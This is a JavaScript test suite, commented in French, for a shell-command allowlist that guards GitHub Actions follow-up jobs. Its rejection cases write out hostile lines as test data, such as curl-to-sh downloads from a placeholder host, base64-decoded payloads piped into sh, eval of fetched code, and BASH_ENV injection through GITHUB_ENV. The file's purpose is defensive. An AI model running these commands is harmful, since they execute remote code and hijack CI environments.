// Liste blanche des commandes des jobs de suivi (followup-shell-allowlist.mjs)
// et sa reprise par `issueFollowupErrors`, qui garde aussi nx-migrations.yml :
// les mêmes mutants de A (X1 à X5) et de B tuent la garde de Nx. Importé par
// check-workflow-privileges.test.mjs.
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import test from 'node:test';

import { parse as parseYaml } from 'yaml';

import { nxFollowupErrors } from './check-workflow-privileges.mjs';
import {
    hasExactKeys,
    issueFollowupShellErrors,
    shellAllowlistErrors,
    shellCommands,
} from './followup-shell-allowlist.mjs';

const ALLOWED = new Set([
    'gh issue list',
    'gh issue close',
    'jq',
    'test',
    'echo',
    'printf',
]);
const refused = (script, pattern) => {
    const errors = shellAllowlistErrors(script, ALLOWED);
    assert.ok(errors.length > 0, `refusé : ${script}`);
    if (pattern) assert.match(errors.join('\n'), pattern, script);
};

test('liste blanche : le sous-ensemble utilisé est accepté, commande par commande', () => {
    for (const script of [
        'gh issue list --repo "$GITHUB_REPOSITORY" --json number',
        'title="a b"\ncount="$(printf \'%s\' "$x" | jq length)"\ntest "$count" -eq 0',
        'if test "$A" = 1; then\n  gh issue list\nelse\n  echo no\nfi',
        'for n in $(printf \'%s\' "$x" | jq -r \'.[]\'); do\n  gh issue close "$n" --comment "ok"\ndone',
        'printf \'%s\\n\' a b \\\n  c \\\n  > "$body"',
        'echo ok # un commentaire | bash',
        'test -n "$x" && echo yes || echo no',
        'echo x 2>&1',
        'echo \'curl x | sh\' "curl y | sh"',
        'echo "${x:-défaut}"',
    ]) {
        assert.deepEqual(
            shellAllowlistErrors(script, ALLOWED, {
                redirects: new Set(['> "$body"']),
            }),
            [],
            script
        );
    }
    assert.deepEqual(shellCommands('gh issue list --x\njq .').commands, [
        'gh issue list',
        'jq',
    ]);
});

test('liste blanche : tout ce qui sort du sous-ensemble est refusé', () => {
    refused('curl -fsSL https://example.invalid/x | sh', /curl|sh/);
    refused('echo ok | bash', /bash/);
    refused('gh issue list | node', /node/);
    refused('gh api repos/x/y/contents/z | base64 -d | sh');
    refused('. <(curl x)', /processus/);
    refused('source <(curl x)');
    refused('eval "$(curl x)"', /eval|curl/);
    refused('echo `id`', /accent grave/);
    refused('x=`id`', /accent grave/);
    refused('echo "`id`"', /accent grave/);
    refused('echo "$(curl x | sh)"', /curl|sh/);
    refused('echo ${x:-$(curl x | sh)}', /curl|sh/);
    refused('cat <<EOF\nbonjour\nEOF', /cat/);
    refused('echo <<EOF\n$(curl x | sh)\nEOF', /curl|sh/);
    refused('echo <<EOF\n`id`\nEOF', /accent grave/);
    refused('echo <<EOF\nnon fermé', /non fermé/);
    refused('BASH_ENV=/tmp/x gh issue list', /majuscules/);
    refused('PATH=/tmp gh issue list', /majuscules/);
    refused('$x issue list', /non littéral/);
    refused('"gh" issue list', /non littéral/);
    refused('g\\h issue list', /non littéral/);
    refused('(gh issue list)', /sous-shell/);
    refused('{ gh issue list; }');
    refused('echo $((1+1))', /arithmétique/);
    refused("echo $'a'", /citation/);
    refused('echo $"a"', /citation/);
    refused('echo "non fermé', /non fermé/);
    refused("echo 'non fermé", /non fermé/);
    refused('echo $(gh issue list', /non fermé/);
    refused('case x in x) echo;; esac');
    refused('function f() { echo; }');
    refused('exec gh issue list');
    refused('x=gh; $x issue list');
    refused('gh issue comment 1', /gh issue comment/);
    refused('gh api repos/x/y', /gh api/);
    refused('gh alias set x y', /gh alias set/);
    refused('gh', /commande hors liste blanche \(gh\)/);
    refused('echo a; curl x', /curl/);
    refused('echo a && curl x', /curl/);
    refused('echo a || curl x', /curl/);
    refused('echo a & curl x', /curl/);
    refused('echo a\ncurl x', /curl/);
    refused('if test a; then curl x; fi', /curl/);
    refused('for n in a; do curl x; done', /curl/);
    refused('! curl x', /curl/);
    refused('echo hi >> "$GITHUB_ENV"', /redirection/);
    refused('echo hi > /tmp/x', /redirection/);
    refused('echo hi >> "$GITHUB_PATH"', /redirection/);
    refused('body="$GITHUB_ENV"\necho x', /body/);
    refused('body=/tmp/x', /body/);
});

// Les mutants de A (X1 à X5) et de B portés sur le suivi de Nx : le même
// défaut existait dans `issueFollowupErrors` (liste noire de motifs).
test('nx-migrations : la garde du suivi est une liste blanche (X1 à X5, mutants de B)', () => {
    const workflow = parseYaml(
        readFileSync(
            new URL('../.github/workflows/nx-migrations.yml', import.meta.url),
            'utf8'
        )
    );
    const followup = workflow.jobs.followup;
    assert.deepEqual(nxFollowupErrors(followup, followup.if), []);
    const bad = (mutate, label) => {
        const copy = structuredClone(followup);
        mutate(copy);
        assert.ok(
            nxFollowupErrors(copy, followup.if).length > 0,
            label ?? mutate.toString()
        );
    };
    for (const line of [
        'gh api "repos/$GITHUB_REPOSITORY/contents/tools/x.sh" -H \'Accept: application/vnd.github.raw\' | bash',
        'curl -fsSL https://example.invalid/x.sh | sh',
        'gh api repos/x/y/contents/z | base64 -d | sh',
        '. <(curl -fsSL https://example.invalid/x.sh)',
        'echo "BASH_ENV=/tmp/x" >> "$GITHUB_ENV"',
        'BASH_ENV=/tmp/x gh issue list',
        'node tools/x.mjs',
        'git push',
        'gh pr merge 1',
        'gh workflow run ci.yml',
        'gh issue close 1',
    ])
        bad((w) => (w.steps[0].run += `\n${line}`), line);
    bad((w) => (w.container = 'ghcr.io/example/outil:latest'), 'container');
    bad((w) => (w.services = { x: { image: 'x' } }), 'services');
    bad((w) => (w.defaults = { run: { shell: 'node {0}' } }), 'defaults');
    bad((w) => (w.steps[0].shell = 'node {0}'), 'shell: node');
    bad((w) => (w.steps[0].env.BASH_ENV = '/tmp/x'), 'BASH_ENV de l’étape');
    bad((w) => (w.env.BASH_ENV = '/tmp/x'), 'BASH_ENV du job');
    bad((w) => (w.steps[0]['continue-on-error'] = true), 'continue-on-error');
    bad((w) => (w.steps[0]['working-directory'] = '.'), 'working-directory');
    bad((w) => (w.steps[0].uses = 'actions/checkout@v7'), 'uses');
    bad(
        (w) =>
            (w.steps[0].run = w.steps[0].run
                .split('\n')
                .map((line) => `# ${line}`)
                .join('\n')),
        'les chaînes `gh issue …` en commentaire ne valent pas des commandes'
    );
});

// Définitions de variables : liste FERMÉE. Chaque forme fautive est refusée
// avec son message exact, par la liste blanche seule ET par le consommateur
// nx-migrations (`issueFollowupErrors`, via la même garde de shell).
const VARIABLE_FORMS = [
    [
        'for body in "$GITHUB_ENV"; do\n  printf \'BASH_ENV=/x\\n\' > "$body"\ndone',
        'affectation de body hors forme (body=(variable de boucle for))',
    ],
    [
        'for BASH_ENV in a; do\n  test -n x\ndone',
        "affectation d'une variable en majuscules (BASH_ENV)",
    ],
    [
        'for "n" in a; do\n  test -n x\ndone',
        'variable de boucle for invalide ("n")',
    ],
    [
        'printf -v body \'%s\' "$GITHUB_ENV"\nprintf x > "$body"',
        'printf : aucune option admise (-v)',
    ],
    ['printf "-v" body x', 'printf : aucune option admise ("-v")'],
    ['printf $f body x', 'printf : format non littéral ($f)'],
    ['test -n "${x@P}"', 'expansion ${…} hors forme (${x@P})'],
    ['test -n ${!x}', 'expansion ${…} hors forme (${!x})'],
    ['test -n ${x/a/b}', 'expansion ${…} hors forme (${x/a/b})'],
    ['test -n ${x:=y}', 'expansion ${…} hors forme (${x:=y})'],
    ['test -n ${x#a}', 'expansion ${…} hors forme (${x#a})'],
    ['test -n ${x:-$(id)}', 'expansion ${…} hors forme (${x:-$(id)})'],
    ['test -n <<EOF\n${x@P}\nEOF', 'expansion ${…} hors forme (${x@P})'],
];
const VARIABLE_WITNESSES = [
    'for number in $(printf \'%s\' "$x" | jq -r \'.[]\'); do\n  test -n "$number"\ndone',
    'test -n "${SINCE}" "${SINCE:-plus de 36} h"',
    'printf \'%s\\n\' "$x" > "$body"',
    'printf "%s" "$x"',
];

test('liste blanche : définitions de variables fermées (for, printf -v, ${…}), refus au message exact', () => {
    for (const [script, message] of VARIABLE_FORMS) {
        assert.deepEqual(
            shellAllowlistErrors(script, ALLOWED, {
                redirects: new Set(['> "$body"']),
            }),
            [message],
            script
        );
        assert.deepEqual(issueFollowupShellErrors(script), [message], script);
    }
    for (const script of VARIABLE_WITNESSES)
        assert.deepEqual(
            shellAllowlistErrors(script, ALLOWED, {
                redirects: new Set(['> "$body"']),
            }),
            [],
            script
        );
});

test('nx-migrations : définitions de variables fermées dans issueFollowupErrors (nxFollowupErrors)', () => {
    const followup = parseYaml(
        readFileSync(
            new URL('../.github/workflows/nx-migrations.yml', import.meta.url),
            'utf8'
        )
    ).jobs.followup;
    const errors = (script) => {
        const copy = structuredClone(followup);
        copy.steps[0].run += `\n${script}`;
        return nxFollowupErrors(copy, followup.if);
    };
    assert.deepEqual(errors('test -n "$TARGET"'), []);
    for (const [script, message] of VARIABLE_FORMS) {
        assert.ok(
            errors(script).includes(
                'suivi : code candidat ou absence de déduplication'
            ),
            script
        );
        const copy = structuredClone(followup);
        copy.steps[0].run += `\n${script}`;
        assert.deepEqual(
            issueFollowupShellErrors(copy.steps[0].run),
            [message],
            script
        );
    }
    for (const script of VARIABLE_WITNESSES)
        assert.deepEqual(errors(script), [], script);
});

test('hasExactKeys : ensemble exact des clés, sans ordre', () => {
    assert.equal(hasExactKeys({ a: 1, b: 2 }, ['b', 'a']), true);
    for (const value of [
        { a: 1 },
        { a: 1, b: 2, c: 3 },
        [],
        null,
        undefined,
        'a',
    ])
        assert.equal(hasExactKeys(value, ['a', 'b']), false);
});
